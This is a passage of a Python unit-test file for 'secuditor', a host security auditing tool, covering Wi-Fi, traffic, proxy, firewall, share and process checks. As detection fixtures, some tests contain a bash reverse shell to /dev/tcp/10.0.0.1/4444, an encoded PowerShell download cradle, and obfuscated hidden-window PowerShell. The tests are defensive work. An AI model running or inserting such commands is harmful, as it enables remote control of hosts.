        # 5. SensitivePaths: ACE data bits, public-only PEM filter, OS Log DB downgrade, SYSVOL GPP scan
        self.assertEqual(SensitivePaths._ace_data_bits(0x00020080), 0)  # READ_CONTROL | READ_ATTRIBUTES only
        self.assertEqual(SensitivePaths._ace_data_bits(0x80000000), 1)  # GENERIC_READ -> FILE_READ_DATA
        self.assertEqual(SensitivePaths._ace_data_bits(0x10000000), 0x000C0007)  # GENERIC_ALL (+ WRITE_DAC | WRITE_OWNER)

        with tempfile.TemporaryDirectory() as tmpdir:
            pub_pem = os.path.join(tmpdir, "corp_ca.pem")
            with open(pub_pem, "w", encoding="utf-8") as fh:
                fh.write("-----BEGIN CERTIFICATE-----\nMIIB...\n-----END CERTIFICATE-----\n")
            priv_pem = os.path.join(tmpdir, "server_key.pem")
            with open(priv_pem, "w", encoding="utf-8") as fh:
                fh.write("-----BEGIN PRIVATE KEY-----\nMIIE...\n-----END PRIVATE KEY-----\n")
            self.assertTrue(SensitivePaths._is_public_only_pem(pub_pem))
            self.assertFalse(SensitivePaths._is_public_only_pem(priv_pem))

            # SYSVOL GPP directory scan
            sysvol_dir = os.path.join(tmpdir, "SYSVOL", "corp.local", "Policies", "{GUID}", "Machine", "Preferences", "Groups")
            os.makedirs(sysvol_dir, exist_ok=True)
            gpp_xml = os.path.join(sysvol_dir, "Groups.xml")
            with open(gpp_xml, "w", encoding="utf-8") as fh:
                fh.write("<Groups/>")
            sp_audit = SensitivePaths()
            with patch.object(sp_audit, "inspect_acl", return_value=("shared", "Shared: AuthUsers")):
                sysvol_findings = sp_audit._scan_target_directory(os.path.join(tmpdir, "SYSVOL"))
            self.assertTrue(any(f["target"].endswith("Groups.xml") for f in sysvol_findings))

        risk_log_db, _, _ = SensitivePaths._classify_file(
            r"C:\Windows\System32\LogFiles\Sum\Current.mdb",
            "shared",
            "Shared: Users",
        )
        self.assertEqual(risk_log_db, "Low")

        # 6. SuspiciousProcesses: cmdline secret redaction + LOLBin not discounted
        redacted = SuspiciousProcesses._format_cmdline_preview(
            "powershell.exe -enc AAAA --password SuperSecret123 --token abcdef"
        )
        self.assertNotIn("SuperSecret123", redacted)
        self.assertNotIn("abcdef", redacted)
        self.assertIn("[REDACTED]", redacted)

        # 7. SummaryReport: LAPS N/A on Domain Controller + Server default PS Remoting Pass
        dc_summary = build_summary_report({
            "domain_settings": {
                "platform": "Windows",
                "domain_role": {"status": "detected", "value": "Primary Domain Controller"},
                "affiliation": {"status": "detected", "value": {"type": "Active Directory", "name": "CORP"}},
                "laps": {"status": "unknown", "value": None},
            },
            "remote_access": {
                "platform": "Windows",
                "checks": {
                    "PowerShell Remoting": "Enabled, Moderate Risk (Server default)",
                    "Remote Desktop": "Disabled (Group Policy)",
                },
            },
        })
        dc_by_elem = {r["element"]: r for r in dc_summary["rows"]}
        self.assertEqual(dc_by_elem["LAPS Protection"]["result"], "N/A")
        self.assertEqual(dc_by_elem["PowerShell Remoting"]["result"], "Pass")
        self.assertEqual(dc_by_elem["Remote Desktop"]["result"], "Pass")


class TestWifiSecurityAudit(unittest.TestCase):
    def test_ie_parsing_sanitization_and_evil_twin_detection(self):
        from secuditor import WifiSecurity

        # BiDi & control chars stripped
        self.assertEqual(WifiSecurity._sanitize_ssid(b"Cafe\x00\xe2\x80\xaeWiFi"), "CafeWiFi")
        self.assertEqual(WifiSecurity._sanitize_ssid(b""), "<Hidden SSID>")

        # RSN IE 48: version=1, group=00:0F:AC:04, 1 pairwise AES-CCMP, 1 AKM SAE (WPA3), RSN caps MFPR=1
        rsn_body = (
            b"\x01\x00"
            + b"\x00\x0f\xac\x04"
            + b"\x01\x00\x00\x0f\xac\x04"
            + b"\x01\x00\x00\x0f\xac\x08"
            + b"\x40\x00"
        )
        ie_bytes = bytes([48, len(rsn_body)]) + rsn_body
        auth, cipher, pmf = WifiSecurity._parse_bss_security_from_ies(ie_bytes, 0x0011)
        self.assertEqual(auth, "WPA3-Personal (SAE)")
        self.assertEqual(cipher, "AES-CCMP")
        self.assertEqual(pmf, "PMF Required")

        # Privacy bit without RSN/WPA -> WEP
        self.assertEqual(WifiSecurity._parse_bss_security_from_ies(b"", 0x0010), ("WEP", "WEP", ""))
        self.assertEqual(WifiSecurity._parse_bss_security_from_ies(b"", 0x0000), ("Open", "None", ""))

        # Evil-Twin detection on same SSID (WPA2 + Open)
        warnings = WifiSecurity._analyze_anomalies(
            [{"ssid": "CorpNet", "auth": "WPA2-Personal", "cipher": "AES-CCMP"}],
            [
                {"ssid": "CorpNet", "bssid": "00:09:0F:11:22:33", "auth": "WPA2-Personal", "risk": "Good", "vendor": "Fortinet"},
                {"ssid": "CorpNet", "bssid": "AA:BB:CC:11:22:33", "auth": "Open", "risk": "High", "vendor": "Randomized MAC"},
            ],
        )
        self.assertTrue(any("Evil Twin" in w["title"] for w in warnings))

    def test_linux_nmcli_parsing_and_view_projections(self):
        from secuditor import WifiSecurity

        audit = WifiSecurity()
        audit.system = "Linux"

        def fake_run(cmd):
            if cmd[:4] == ["nmcli", "-t", "-f", "DEVICE,TYPE,STATE"]:
                return "wlan0:wifi:connected\n"
            if "wifi" in cmd and "list" in cmd:
                return (
                    r"*:OfficeNet:00\:09\:0F\:AA\:BB\:CC:WPA2:36:5180 MHz:82:wlan0" + "\n"
                    r" :FreeCafe:02\:11\:22\:33\:44\:55:--:6:2437 MHz:55:wlan0" + "\n"
                )
            return None

        with (
            patch("shutil.which", side_effect=lambda c: "/usr/bin/nmcli" if c == "nmcli" else None),
            patch.object(audit, "_run", side_effect=fake_run),
        ):
            full = audit.audit(view="all")
            ssid_only = audit.audit(view="ssid")
            sec_only = audit.audit(view="security")

        self.assertEqual(full["status"], "ok")
        self.assertEqual(len(full["current_connections"]), 1)
        self.assertEqual(full["current_connections"][0]["ssid"], "OfficeNet")
        self.assertEqual(full["current_connections"][0]["vendor"], "Fortinet")
        self.assertEqual(ssid_only["active_ssids"], ["OfficeNet"])
        self.assertEqual(ssid_only["nearby_ssids"], ["OfficeNet", "FreeCafe"])
        self.assertEqual(len(sec_only["insecure_networks"]), 1)
        self.assertEqual(sec_only["insecure_networks"][0]["ssid"], "FreeCafe")
        self.assertIn("OfficeNet", WifiSecurity.format_report(ssid_only))
        self.assertIn("FreeCafe", WifiSecurity.format_report(sec_only))


class TestTrafficFlowAudit(unittest.TestCase):
    def test_etw_payload_parsing_ipv4_and_ipv6(self):
        import struct
        from secuditor.traffic_flow import _EtwNetworkCapture

        # Event 10: IPv4 TCP SEND OUT
        raw_v4 = struct.pack(
            "<II4s4s",
            1234,
            512,
            socket.inet_aton("93.184.216.34"),
            socket.inet_aton("192.168.1.20"),
        ) + struct.pack(">HH", 443, 55123)
        evt4 = _EtwNetworkCapture.parse_user_data(10, raw_v4)
        self.assertEqual(evt4["pid"], 1234)
        self.assertEqual(evt4["proto"], "TCP")
        self.assertEqual(evt4["direction"], "OUT")
        self.assertEqual(evt4["r_ip"], "93.184.216.34")
        self.assertEqual(evt4["r_port"], 443)
        self.assertEqual(evt4["l_port"], 55123)

        # Event 59: IPv6 UDP RECV IN
        raw_v6 = struct.pack(
            "<II16s16s",
            999,
            128,
            socket.inet_pton(socket.AF_INET6, "2001:db8::2"),
            socket.inet_pton(socket.AF_INET6, "2001:db8::1"),
        ) + struct.pack(">HH", 53, 40000)
        evt6 = _EtwNetworkCapture.parse_user_data(59, raw_v6)
        self.assertEqual(evt6["proto"], "UDP")
        self.assertEqual(evt6["direction"], "IN")
        self.assertEqual(evt6["r_ip"], "2001:db8::2")
        self.assertEqual(evt6["r_port"], 53)

    def test_polling_capture_filters_ports_direction_protocol_and_process(self):
        from secuditor import TrafficFlow

        audit = TrafficFlow(interval=0.01)
        audit.system = "Linux"

        def _mk_conn(sock_type, lip, lport, rip, rport, status, pid):
            return types.SimpleNamespace(
                type=sock_type,
                laddr=types.SimpleNamespace(ip=lip, port=lport),
                raddr=types.SimpleNamespace(ip=rip, port=rport) if rip else None,
                status=status,
                pid=pid,
            )

        fake_conns = [
            _mk_conn(socket.SOCK_STREAM, "192.168.1.20", 51000, "93.184.216.34", 80, "ESTABLISHED", 101),
            _mk_conn(socket.SOCK_STREAM, "192.168.1.20", 51001, "93.184.216.34", 443, "ESTABLISHED", 102),
            _mk_conn(socket.SOCK_DGRAM, "192.168.1.20", 5353, "224.0.0.251", 5353, "NONE", 103),  # noise port
            _mk_conn(socket.SOCK_STREAM, "192.168.1.20", 51002, "192.168.1.1", 80, "ESTABLISHED", 101),  # LAN
        ]
        names = {101: "curl", 102: "chrome", 103: "avahi"}
        streamed = []

        with (
            patch.object(audit, "_get_default_interface_and_ip", return_value=("eth0", "192.168.1.20")),
            patch("psutil.net_connections", return_value=fake_conns),
            patch.object(audit, "_get_process_name", side_effect=lambda pid: names.get(pid, "N/A")),
        ):
            report = audit.audit(
                ports=[80],
                directions=["OUT"],
                protocols=["TCP"],
                process="curl",
                duration=0.02,
                on_flow=streamed.append,
            )

        self.assertEqual(report["mode"], "User-mode polling")
        self.assertEqual(report["flow_count"], 1)
        self.assertEqual(len(streamed), 1)
        self.assertEqual(report["flows"][0]["process"], "curl")
        self.assertEqual(report["flows"][0]["direction"], "OUT")
        self.assertEqual(report["flows"][0]["destination"], "93.184.216.34:80")
        rendered = TrafficFlow.format_report(report)
        self.assertIn("[FLOW] TCP OUT curl", rendered)


class TestSection1RegressionFixes(unittest.TestCase):
    def test_suspicious_processes_dev_tcp_mdns_and_inbound_only(self):
        from secuditor.suspicious_processes import SuspiciousProcessesAudit

        compiled = dict(
            SuspiciousProcessesAudit._compile_cmd_patterns(
                SuspiciousProcessesAudit._POSIX_CMD_PATTERNS
            )
        )
        self.assertIsNotNone(compiled["/dev/tcp/"].search("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"))
        self.assertIsNotNone(compiled["/dev/udp/"].search("cat < /dev/udp/10.0.0.1/53"))
        self.assertIn("mdnsresponder", SuspiciousProcessesAudit._POSIX_KNOWN_SYSTEM)

    def test_ssl_interception_ip_san_and_proxy_parsing(self):
        from secuditor import ssl_interception as ssl_mod

        self.assertFalse(hasattr(ssl_mod, "PUBLIC_CAS"))
        audit = ssl_mod.SSLInterceptionAudit()
        self.assertTrue(audit._host_matches_pattern("1.1.1.1", "1.1.1.1"))
        self.assertTrue(audit._host_matches_pattern("2606:4700:4700::1111", "2606:4700:4700:0:0:0:0:1111"))
        self.assertIsNone(audit._parse_proxy_host_port("socks5://127.0.0.1:9050"))
        self.assertEqual(
            audit._parse_proxy_host_port("http=http://p1:8080;https=http://p2:8443"),
            ("p2", 8443),
        )

    def test_suspicious_proxy_linux_empty_path_signature(self):
        from secuditor.suspicious_proxy import SuspiciousProxyAudit

        audit = SuspiciousProxyAudit()
        audit.system = "Linux"
        self.assertEqual(audit._get_binary_signature(""), ("Not Applicable", ""))

    def test_wifi_macos_disconnected_redacted_owe_and_band(self):
        import json
        from secuditor.wifi_security import WifiSecurityAudit

        audit = WifiSecurityAudit()
        audit.system = "Darwin"
        payload = json.dumps({
            "SPAirPortDataType": [{
                "spairport_airport_interfaces": [{
                    "_name": "en0",
                    "spairport_status_information": "spairport_status_not_connected",
                    "spairport_current_network_information": {
                        "_name": "CorpNet",
                        "spairport_security_mode": "spairport_security_mode_wpa2_wpa3_enterprise",
                        "spairport_network_bssid": "AA:BB:CC:DD:EE:FF",
                        "spairport_signal_noise": "-55 dBm / -90 dBm",
                        "spairport_network_rate": "866 Mbps",
                    },
                    "spairport_airport_other_local_wireless_networks": [
                        {
                            "_name": "<redacted>",
                            "spairport_security_mode": "",
                            "spairport_network_bssid": "00:11:22:33:44:55",
                            "spairport_network_channel": "36 (5 GHz, 80 MHz)",
                        },
                        {
                            "_name": "<redacted>",
                            "spairport_security_mode": "spairport_security_mode_enhanced_open",
                            "spairport_network_bssid": "66:77:88:99:AA:BB",
                            "spairport_network_channel": "149 (5 GHz, 80 MHz)",
                        },
                    ],
                }]
            }]
        })
        with patch.object(audit, "_run", return_value=payload):
            report = audit._collect_macos()

        self.assertEqual(report["interfaces"][0]["state"], "Disconnected")
        self.assertTrue(report["location_blocked"])
        self.assertEqual(report["current_connections"][0]["auth"], "WPA2/WPA3-Enterprise")
        self.assertEqual(report["current_connections"][0]["tx_mbps"], 866.0)
        self.assertEqual(report["networks"][0]["auth"], "Unknown")
        self.assertEqual(report["networks"][0]["band"], "5 GHz")
        self.assertEqual(report["networks"][1]["auth"], "OWE (Enhanced Open)")
        self.assertEqual(report["warnings"], [])
        cur_view = audit.filter_view(report, view="current")
        self.assertIn("Location privacy", audit.format_report(cur_view))

    def test_endpoint_macos_gatekeeper_timemachine_and_summary(self):
        from secuditor.endpoint_security import SecuritySettingsAudit
        from secuditor.summary_report import build_summary_report

        audit = SecuritySettingsAudit()
        audit.system = "Darwin"

        def fake_res(args, **_kwargs):
            if args == ["spctl", "--status"]:
                return (1, "assessments disabled\n", "")
            if args == ["tmutil", "destinationinfo"]:
                return (0, "Name : BackupDisk\n", "")
            return None

        with (
            patch("secuditor.endpoint_security.run_command_result", side_effect=fake_res),
            patch.object(audit, "_run", return_value=None),
            patch("psutil.process_iter", return_value=[]),
            patch("os.path.exists", return_value=False),
        ):
            checks = audit._macos_audit()

        self.assertEqual(checks["Gatekeeper"], "Disabled")
        self.assertEqual(checks["Time Machine Backups"], "Configured")

        summary = build_summary_report({
            "endpoint_security": {"platform": "Darwin", "checks": checks},
        })
        by_el = {r["element"]: r for r in summary["rows"]}
        self.assertEqual(by_el["Elevation Prompt"]["result"], "Fail")
        self.assertEqual(by_el["System Restore"]["result"], "Pass")
        self.assertEqual(by_el["System Restore"]["status"], "Enforced")

        # Linux MAC Unknown -> N/A; vendor with 'off' doesn't false-Fail
        lin_summary = build_summary_report({
            "endpoint_security": {
                "platform": "Linux",
                "checks": {
                    "Endpoint Protection": [],
                    "Mandatory Access Control": "Unknown",
                    "Host-based Firewall": "OffshoreFW (Unknown)",
                },
            },
        })
        lin_el = {r["element"]: r for r in lin_summary["rows"]}
        self.assertEqual(lin_el["Endpoint Protection"]["result"], "N/A")
        self.assertEqual(lin_el["Host-based Firewall"]["result"], "N/A")

        # Windows Remote Access 'Unknown Risk' -> N/A
        win_summary = build_summary_report({
            "remote_access": {
                "platform": "Windows",
                "checks": {"WinRM": "Enabled, Unknown Risk (Exposure unknown)"},
            },
        })
        win_el = {r["element"]: r for r in win_summary["rows"]}
        self.assertEqual(win_el["WinRM Service"]["result"], "N/A")

    def test_shared_folders_admin_share_and_macos_nested_blocks(self):
        from secuditor.shared_folders import SharedFoldersAudit

        self.assertTrue(SharedFoldersAudit._is_builtin_admin_share("C$"))
        self.assertTrue(SharedFoldersAudit._is_builtin_admin_share("ADMIN$"))
        self.assertFalse(SharedFoldersAudit._is_builtin_admin_share("Finance$"))

        audit = SharedFoldersAudit()
        audit.system = "Darwin"
        sharing_out = (
            "name:\tPublicDrop\n"
            "path:\t/Users/Shared/Drop\n"
            "\tafp: {\n\t\tname:\tPublicDrop\n\t\tshared:\t0\n\t\tguest access:\t0\n\t}\n"
            "\tsmb: {\n\t\tname:\tPublicDrop\n\t\tshared:\t1\n\t\tguest access:\t1\n\t}\n\n"
            "name:\tDisabledShare\n"
            "path:\t/Users/Shared/Off\n"
            "\tafp: {\n\t\tshared:\t0\n\t}\n"
            "\tsmb: {\n\t\tshared:\t0\n\t}\n"
        )
        with (
            patch.object(audit, "_run", return_value=sharing_out),
            patch.object(audit, "_posix_path_permissions", return_value=(["POSIX mode: 0o755"], False)),
        ):
            shares = audit._macos_shares()

        self.assertEqual(len(shares), 1)
        self.assertEqual(shares[0]["name"], "PublicDrop")
        self.assertEqual(shares[0]["protocol"], "SMB")
        self.assertTrue(shares[0]["everyone_accessible"])

    def test_sshd_first_wins_gateway_ssl_fallback_and_system_lspci(self):
        import ssl
        import tempfile
        import urllib.error
        from secuditor.gateway_discovery import GatewayDiscoveryAudit
        from secuditor.remote_access import RemoteAccessAudit
        from secuditor.system_settings import SystemSettingsAudit
        from secuditor.traffic_flow import TrafficFlowAudit

        # 1. sshd_config first-wins + stops at Match
        with tempfile.TemporaryDirectory() as tmpdir:
            cfg = os.path.join(tmpdir, "sshd_config")
            with open(cfg, "w", encoding="utf-8") as fh:
                fh.write("PermitRootLogin no\nPermitRootLogin yes\nMatch User admin\nPermitRootLogin yes\n")
            parsed = RemoteAccessAudit._parse_sshd_config(cfg)
            self.assertEqual(parsed["permitrootlogin"], "no")

        # 2. gateway_discovery get_external_ip retries on URLError(ssl.SSLError) & TTL fallback without MAC
        gw = GatewayDiscoveryAudit()
        self.assertEqual(gw.lookup_vendor(None, ping_reply="TTL=64"), "Likely Linux/Unix device")
        calls = []

        class FakeResp:
            def __enter__(self):
                return self

            def __exit__(self, *_a):
                return False

            def read(self, _n=-1):
                return b"203.0.113.5"

        def fake_urlopen(_req, timeout=None, context=None):
            calls.append(context)
            if len(calls) == 1:
                raise urllib.error.URLError(ssl.SSLError("cert verify failed"))
            return FakeResp()

        with patch("urllib.request.urlopen", side_effect=fake_urlopen):
            ip = gw.get_external_ip()
        self.assertEqual(ip, "203.0.113.5")
        self.assertEqual(len(calls), 2)

        # 3. system_settings 4-digit PCI domain lspci & removed dead method
        self.assertFalse(hasattr(SystemSettingsAudit, "scan_network_adapters"))
        sys_audit = SystemSettingsAudit()
        sys_audit.system = "Linux"
        with (
            patch("shutil.which", return_value="/usr/bin/lspci"),
            patch.object(sys_audit, "_run", return_value="0000:00:02.0 VGA compatible controller: NVIDIA Corporation AD104\n"),
        ):
            hw = sys_audit._hardware_details()
        self.assertEqual(hw["gpu_manufacturer"], "NVIDIA")
        self.assertTrue(hw["gpu_model"].startswith("NVIDIA Corporation"))

        # 4. traffic_flow IPv6 bracketing & case-insensitive fe80 noise check
        self.assertEqual(TrafficFlowAudit._fmt_endpoint("2001:db8::1", 443), "[2001:db8::1]:443")
        self.assertTrue(TrafficFlowAudit._is_noise_ip_or_port("FE80::1", 50000, 443))


class TestV250LiteParityUpdates(unittest.TestCase):
    def test_v250_hosts_file_firewall_weak_rules_and_endpoint_fixes(self):
        import tempfile
        from secuditor.endpoint_security import SecuritySettingsAudit
        from secuditor.network_settings import NetworkSettingsAudit

        # 1. Hosts file tampering audit
        with tempfile.TemporaryDirectory() as tmpdir:
            hosts_file = os.path.join(tmpdir, "hosts")
            with open(hosts_file, "w", encoding="utf-8") as fh:
                fh.write(
                    "127.0.0.1 localhost\n"
                    "127.0.0.1 windowsupdate.com\n"
                    "10.10.10.5 intranet.corp\n"
                    "0.0.0.0 tracker.example\n"
                )
            net_audit = NetworkSettingsAudit()
            net_audit.system = "Linux"
            real_isfile = os.path.isfile
            real_getsize = os.path.getsize
            real_open = builtins.open

            with (
                patch("os.path.isfile", side_effect=lambda p: True if p == "/etc/hosts" else real_isfile(p)),
                patch("os.path.getsize", side_effect=lambda p: real_getsize(hosts_file) if p == "/etc/hosts" else real_getsize(p)),
                patch("builtins.open", side_effect=lambda p, *a, **kw: real_open(hosts_file, *a, **kw) if p == "/etc/hosts" else real_open(p, *a, **kw)),
            ):
                findings = net_audit._inspect_hosts_file()

        self.assertTrue(any("[!] Suspicious redirect: 127.0.0.1 -> windowsupdate.com" in f for f in findings))
        self.assertTrue(any("Custom redirect: 10.10.10.5 -> intranet.corp" in f for f in findings))
        self.assertTrue(any("Loopback/sinkhole entries: 1" in f for f in findings))

        # 2. Windows Firewall weak rules parser
        rules = [
            ("R1", "v2.31|Action=Allow|Active=TRUE|Dir=In|Profile=Public|Name=AnyAny|"),
            ("R2", "v2.31|Action=Allow|Active=TRUE|Dir=In|Profile=Private|App=C:\\Windows\\System32\\powershell.exe|Name=PSAllow|"),
            ("R3", "v2.31|Action=Allow|Active=TRUE|Dir=In|Profile=Public|Protocol=6|LPort=3389|Name=PubRDP|"),
            ("R4", "v2.31|Action=Allow|Active=TRUE|Dir=In|Profile=Public|Security=AuthEnc|Name=IPsecSafe|"),
        ]
        fw_findings = SecuritySettingsAudit._parse_firewall_rule_findings(rules, {"Domain", "Private", "Public"})
        cats = {c for c, _ in fw_findings}
        self.assertEqual(cats, {"Any-Any Rule", "LOLBin Inbound", "Public Risky Port"})

        # 3. BitLocker shell code 0 stays Unknown (allows fallback), USB AutoRun 0 -> Enabled, HVCI unsupported VM
        end_audit = SecuritySettingsAudit()
        end_audit.system = "Windows"
        ps_payload = {
            "defender": {"AMServiceEnabled": True, "AntivirusEnabled": True, "RealTimeProtectionEnabled": True},
            "av": [],
            "fw": [],
            "dep": 3,
            "dg_running": [],
            "dg_available": [0],
            "exec_policy": "RemoteSigned",
            "bitlocker": {"source": "shell", "values": [0]},
            "sb_wmi": True,
        }
        with (
            patch.object(end_audit, "_windows_ps_bundle", return_value=ps_payload),
            patch.object(end_audit, "_windows_firewall_managed_by", return_value={"managed": False, "product_name": None}),
            patch.object(end_audit, "_windows_firewall_state", return_value="On"),
            patch.object(end_audit, "_windows_firewall_weak_rules", return_value=[]),
            patch.object(end_audit, "_windows_auto_screen_lock", return_value="Default (Sleep lock enabled)"),
            patch.object(end_audit, "_windows_macro_policy", return_value=["N/A (Office Not Installed)"]),
            patch.object(end_audit, "_windows_defender_asr", return_value="Not Configured"),
            patch.object(end_audit, "_windows_defender_exclusions", return_value="None (0 exclusions configured)"),
            patch.object(end_audit, "_windows_uac", return_value="Prompt for consent"),
            patch.object(end_audit, "_windows_powershell_hardening", return_value="Default"),
            patch.object(end_audit, "_windows_application_control", return_value="Not Configured"),
            patch.object(end_audit, "_windows_anonymous_access", return_value="Restricted"),
            patch.object(end_audit, "_windows_efs_scan", return_value="No encrypted files"),
            patch.object(end_audit, "_windows_bitlocker_manage_bde", return_value="N/A (Feature Not Installed)"),
            patch.object(end_audit, "_windows_system_restore", return_value="N/A (Windows Server)"),
            patch("secuditor.endpoint_security.is_windows_server", return_value=True),
            patch(
                "secuditor.endpoint_security.read_registry_value",
                side_effect=lambda _r, _p, name: 0 if name == "NoDriveTypeAutoRun" else None,
            ),
        ):
            checks = end_audit._windows_audit()

        self.assertEqual(checks["Core Isolation"], "N/A (Unsupported Hardware/VM)")
        self.assertEqual(checks["BitLocker Drive Encryption"], "N/A (Feature Not Installed)")
        self.assertEqual(checks["USB AutoRun"], "Enabled")

    def test_v250_summary_report_winrm_and_shared_folders(self):
        from secuditor.remote_access import RemoteAccessAudit
        from secuditor.shared_folders import SharedFoldersAudit
        from secuditor.summary_report import build_summary_report

        # 1. Summary report fixes
        summary = build_summary_report({
            "endpoint_security": {
                "platform": "Windows",
                "checks": {
                    "Host-based Firewall": "Windows Firewall (On (Weak Rules))",
                    "UAC Elevation": "Access Denied",
                },
            },
            "remote_access": {
                "platform": "Windows",
                "checks": {
                    "Bluetooth": "Not Detected",
                    "FTP Service": "Running, No Active Listener",
                },
            },
            "shared_folders": {
                "count": 2,
                "exposed_count": 0,
                "shares": [
                    {"name": "C$", "admin_share": True, "everyone_accessible": False, "permissions": ["BUILTIN\\Administrators: Full Control"]},
                    {"name": "TeamShare", "admin_share": False, "everyone_accessible": False, "permissions": ["(Access denied)"]},
                ],
            },
        })
        by_el = {r["element"]: r for r in summary["rows"]}
        self.assertEqual(by_el["Host-based Firewall"]["status"], "Exposed")
        self.assertEqual(by_el["Host-based Firewall"]["result"], "Fail")
        self.assertEqual(by_el["Host-based Firewall"]["reference"], "Windows Firewall")
        self.assertEqual(by_el["Elevation Prompt"]["result"], "N/A")
        self.assertEqual(by_el["Bluetooth Component"]["result"], "N/A")
        self.assertEqual(by_el["FTP Service"]["result"], "Pass")
        self.assertEqual(by_el["Shared Folders"]["result"], "N/A")

        # Bluetooth Moderate Risk -> Fail
        bt_sum = build_summary_report({
            "remote_access": {
                "platform": "Windows",
                "checks": {"Bluetooth": "Enabled, Moderate Risk (Nearby Sharing = Everyone)"},
            },
        })
        self.assertEqual(bt_sum["rows"][0]["result"], "Fail")

        # 2. WinRM non-admin verdict parity
        svc = {"status": "Enabled", "running": True}
        unk_l = {"http": False, "https": False, "unknown": True}
        with patch("secuditor.remote_access.is_windows_server", return_value=False):
            self.assertIn("Moderate Risk", RemoteAccessAudit._winrm_verdict(svc, unk_l, [5985], "Medium", encrypted=True))
            self.assertIn("High Risk", RemoteAccessAudit._winrm_verdict(svc, unk_l, [5986], "Critical", encrypted=True))

        # 3. SharedFolders filters non-disk Type=1 (Print Queue)
        sf = SharedFoldersAudit()
        sf.system = "Windows"
        with (
            patch.object(sf, "_windows_shares_netapi", return_value=[
                {"Name": "PrinterShare", "Path": "", "Description": "Printer", "Type": 1},
                {"Name": "C$", "Path": "C:\\", "Description": "Default", "Type": 0x80000000},
            ]),
            patch.object(sf, "_windows_dacl_permissions", return_value=(["Administrators: Full Control"], False)),
        ):
            res = sf.get_shared_folders()
        self.assertEqual(res["count"], 1)
        self.assertEqual(res["custom_count"], 0)
        self.assertEqual(res["shares"][0]["name"], "C$")

    def test_v250_ssl_proxy_sensitive_paths_and_gateway(self):
        import tempfile
        from secuditor.gateway_discovery import GatewayDiscoveryAudit
        from secuditor.sensitive_paths import SensitivePathsAudit
        from secuditor.ssl_interception import SSLInterceptionAudit
        from secuditor.suspicious_proxy import SuspiciousProxyAudit

        # 1. Space-separated WinHTTP proxy parsing
        self.assertEqual(
            SSLInterceptionAudit._parse_proxy_host_port("http=p1.local:8080 https=p2.local:8443"),
            ("p2.local", 8443),
        )

        # 2. WinINet PAC-only GPO sets policy_enforced=True & aggregates multiple hives
        prx = SuspiciousProxyAudit()
        prx.system = "Windows"
        reg_vals = {
            ("HKCU", "ProxyEnable"): 1,
            ("HKCU", "ProxyServer"): "127.0.0.1:8080",
            ("HKLM", "ProxyEnable"): 1,
            ("HKLM", "ProxyServer"): "10.0.0.5:3128",
        }

        def fake_reg(hive, subkey, name):
            if "Policies" in subkey and name == "AutoConfigURL":
                return "http://corp.local/proxy.pac"
            if "Policies" in subkey:
                return 0 if name == "ProxyEnable" else None
            return reg_vals.get((hive, name))

        with patch("secuditor.suspicious_proxy.read_registry_value", side_effect=fake_reg):
            wininet = prx._collect_wininet()
        self.assertTrue(wininet["policy_enforced"])
        self.assertIn("127.0.0.1:8080", wininet["raw_manual"])
        self.assertIn("10.0.0.5:3128", wininet["raw_manual"])

        # 3. Content-first _is_public_only_pem catches PRIVATE KEY inside cacert.pem
        self.assertNotIn("cacert.pem", SensitivePathsAudit._KNOWN_BENIGN_FILES)
        with tempfile.TemporaryDirectory() as tmpdir:
            evil_ca = os.path.join(tmpdir, "cacert.pem")
            with open(evil_ca, "w", encoding="utf-8") as fh:
                fh.write("-----BEGIN CERTIFICATE-----\nAAA\n-----END CERTIFICATE-----\n-----BEGIN PRIVATE KEY-----\nSECRET\n-----END PRIVATE KEY-----\n")
            self.assertFalse(SensitivePathsAudit._is_public_only_pem(evil_ca))
            good_ca = os.path.join(tmpdir, "cert.pem")
            with open(good_ca, "w", encoding="utf-8") as fh:
                fh.write("-----BEGIN CERTIFICATE-----\nAAA\n-----END CERTIFICATE-----\n")
            self.assertTrue(SensitivePathsAudit._is_public_only_pem(good_ca))

        # 4. Gateway expanded VPN keywords & multi-interface NAT fallback
        gw = GatewayDiscoveryAudit()
        gw.system = "Windows"
        with (
            patch("psutil.net_if_stats", return_value={"Cisco AnyConnect": types.SimpleNamespace(isup=True)}),
            patch("psutil.net_if_addrs", return_value={}),
        ):
            self.assertIn("Cisco AnyConnect", gw.detect_vpn())
        with patch(
            "psutil.net_if_addrs",
            return_value={"eth0": [types.SimpleNamespace(family=socket.AF_INET, address="192.168.1.50")]},
        ):
            self.assertEqual(gw.detect_nat(None, "93.184.216.34"), "Detected")
            self.assertEqual(gw.detect_nat(None, "192.168.1.50"), "Not Detected")

    def test_v250_suspicious_processes_behavioral_upgrades(self):
        import base64
        from secuditor.suspicious_processes import SuspiciousProcessesAudit

        self.assertTrue(SuspiciousProcessesAudit._is_unc_path(r"\\evil.local\share\payload.exe"))
        self.assertTrue(SuspiciousProcessesAudit._is_unc_path(r"\\?\UNC\evil.local\share\payload.exe"))
        self.assertFalse(SuspiciousProcessesAudit._is_unc_path(r"\\?\C:\Windows\System32\cmd.exe"))

        self.assertEqual(SuspiciousProcessesAudit._extract_exec_name(r"cmd /c C:\foo\bar.exe"), "cmd")
        self.assertIn("powerpnt.exe", SuspiciousProcessesAudit._WINDOWS_SUSPICIOUS_PARENTS["powershell.exe"])
        self.assertIn("w3wp.exe", SuspiciousProcessesAudit._WINDOWS_SUSPICIOUS_PARENTS["powershell.exe"])
        self.assertIn("wmiprvse.exe", SuspiciousProcessesAudit._WINDOWS_SUSPICIOUS_PARENTS["powershell.exe"])

        compiled = SuspiciousProcessesAudit._compile_cmd_patterns(SuspiciousProcessesAudit._WINDOWS_CMD_PATTERNS)
        encoded = base64.b64encode("iex (New-Object Net.WebClient)".encode("utf-16le")).decode("ascii")
        dec_hits, esc_obf = SuspiciousProcessesAudit._inspect_cmdline_obfuscation(
            f"powershell.exe -enc {encoded}", True, compiled
        )
        self.assertIn("iex", dec_hits)
        self.assertFalse(esc_obf)

        _, esc_obf2 = SuspiciousProcessesAudit._inspect_cmdline_obfuscation(
            "cmd.exe /c p^o^w^e^r^s^h^e^l^l -nop -w hidden", True, compiled
        )
        self.assertTrue(esc_obf2)

        if os.name == "nt":
            cmd_path = os.path.join(os.environ.get("SystemRoot", r"C:\Windows"), "System32", "cmd.exe")
            if os.path.isfile(cmd_path):
                names = SuspiciousProcessesAudit._get_pe_original_names(cmd_path, {})
                self.assertIn("cmd.exe", names)

    def test_v250_wifi_rsn_fallback_and_traffic_flow_updates(self):
        import struct
        from secuditor.traffic_flow import TrafficFlowAudit, _EtwNetworkCapture
        from secuditor.wifi_security import WifiSecurityAudit

